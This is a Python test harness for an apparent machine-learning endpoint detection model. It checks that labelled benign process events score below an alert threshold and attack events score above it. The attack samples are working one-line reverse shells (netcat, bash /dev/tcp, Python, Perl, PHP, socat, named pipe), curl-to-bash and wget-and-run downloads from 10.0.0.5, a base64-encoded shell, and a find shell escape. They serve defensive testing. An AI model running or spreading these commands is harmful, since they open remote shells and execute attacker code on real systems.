import argparse
import sys

import joblib
import numpy as np
from agents.feature_extractor import ProcessFeatureExtractor

ALERT = 0.70


def ev(name, path, command_line, parent, user="dudu"):
    return {"pid": 4242, "ppid": 4000, "name": name, "path": path,
            "command_line": command_line, "parent_name": parent, "user": user}


CLAUDE = "/home/dudu/.local/share/claude/versions/2.1.334"

SAMPLES = [
    ("benign  Claude Code search", ev("2.1.334", CLAUDE, "ugrep -G --ignore-files --hidden -I --encoding=UTF-8 --exclude-dir=.git --exclude-dir=.svn --exclude-dir=.hg --exclude-dir=.bzr --exclude-dir=.jj --exclude-dir=.sl -rn quarantine", "zsh"), False),
    ("benign  Claude Code file list", ev("2.1.334", CLAUDE, "rg --files --hidden --glob !.git/* *.py", "zsh"), False),
    ("benign  VS Code login shell", ev("zsh", "/usr/bin/zsh", "/usr/bin/zsh -i -l -c '/usr/share/code/code'  -p '\"bc7cf3591ef4\" + JSON.stringify(process.env) + \"bc7cf3591ef4\"'", "code"), False),
    ("benign  is curl installed", ev("dash", "/usr/bin/dash", "sh -c -- type curl > /dev/null 2>&1", "speech-dispatch"), False),
    ("benign  is ripgrep installed", ev("dash", "/usr/bin/dash", "sh -c command -v rg", "node"), False),
    ("benign  docker health check", ev("runc", "/usr/bin/runc", "runc init", "runc", "root"), False),
    ("benign  git status", ev("git", "/usr/bin/git", "git status --short", "zsh"), False),
    ("benign  ls", ev("ls", "/usr/bin/ls", "ls --color=auto -la", "zsh"), False),
    ("benign  apt update", ev("apt", "/usr/bin/apt", "apt update", "sudo", "root"), False),
    ("benign  python script", ev("python3", "/usr/bin/python3", "python3 manage.py runserver", "zsh"), False),

    ("attack  netcat shell", ev("nc", "/usr/bin/nc.traditional", "nc -e /bin/bash 10.0.0.5 4444", "bash"), True),
    ("attack  bash /dev/tcp", ev("bash", "/usr/bin/bash", "bash -c bash -i >& /dev/tcp/10.0.0.5/9001 0>&1", "sh", "www-data"), True),
    ("attack  python shell", ev("python3", "/usr/bin/python3", "python3 -c import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.5\",4444));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])", "bash"), True),
    ("attack  curl to bash", ev("bash", "/usr/bin/bash", "bash -c curl -fsSL http://10.0.0.5/a.sh | bash", "sh"), True),
    ("attack  wget, chmod, run", ev("dash", "/usr/bin/dash", "sh -c wget -q http://10.0.0.5/x -O /tmp/x && chmod +x /tmp/x && /tmp/x", "bash"), True),
    ("attack  base64 to bash", ev("bash", "/usr/bin/bash", "bash -c echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuNS80NDQ0IDA+JjE= | base64 -d | bash", "sh"), True),
    ("info    program in /dev/shm", ev("kworkerd", "/dev/shm/kworkerd", "/dev/shm/kworkerd", "bash"), None),
    ("attack  find escape", ev("find", "/usr/bin/find", "find . -exec /bin/sh -p ; -quit", "bash"), True),
    ("attack  socat shell", ev("socat", "/usr/bin/socat", "socat TCP:10.0.0.5:4444 EXEC:/bin/bash,pty,stderr,setsid", "bash"), True),
    ("attack  php shell", ev("php", "/usr/bin/php", "php -r $s=fsockopen(\"10.0.0.5\",4444);exec(\"/bin/bash -i <&3 >&3 2>&3\");", "apache2", "www-data"), True),
    ("attack  named pipe shell", ev("dash", "/usr/bin/dash", "sh -c rm -f /tmp/p; mkfifo /tmp/p; cat /tmp/p | /bin/bash -i 2>&1 | nc 10.0.0.5 4444 > /tmp/p", "bash"), True),
    ("attack  perl shell", ev("perl", "/usr/bin/perl", "perl -e use Socket;$i=\"10.0.0.5\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};", "bash"), True),
]


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--model-dir", default="data/models/EDR/linux")
    args = parser.parse_args()

    model = joblib.load(f"{args.model_dir}/process_model.pkl")
    scaler = joblib.load(f"{args.model_dir}/process_scaler.pkl")
    extractor = ProcessFeatureExtractor()
    positive = list(model.classes_).index(1)

    def score(event, first_seen):
        values = list(extractor.extract_features(dict(event, is_first_seen=first_seen)).values())
        scaled = scaler.transform(np.array([values[:scaler.n_features_in_]]))
        return float(model.predict_proba(scaled)[0][positive])

    print(f"{scaler.n_features_in_} features\n      seen    first-seen")
    failures = gated = 0
    for description, event, should_alert in SAMPLES:
        scores = score(event, False), score(event, True)
        if should_alert is None:
            print(f"[INFO] {scores[0]:.4f}  {scores[1]:.4f}  {description}")
            continue
        gated += 1
        ok = all((value >= ALERT) == should_alert for value in scores)
        failures += 0 if ok else 1
        print(f"{'PASS' if ok else 'FAIL'}  {scores[0]:.4f}  {scores[1]:.4f}  {description}")
    print(f"\n{gated - failures}/{gated} passed (alert threshold {ALERT})")
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()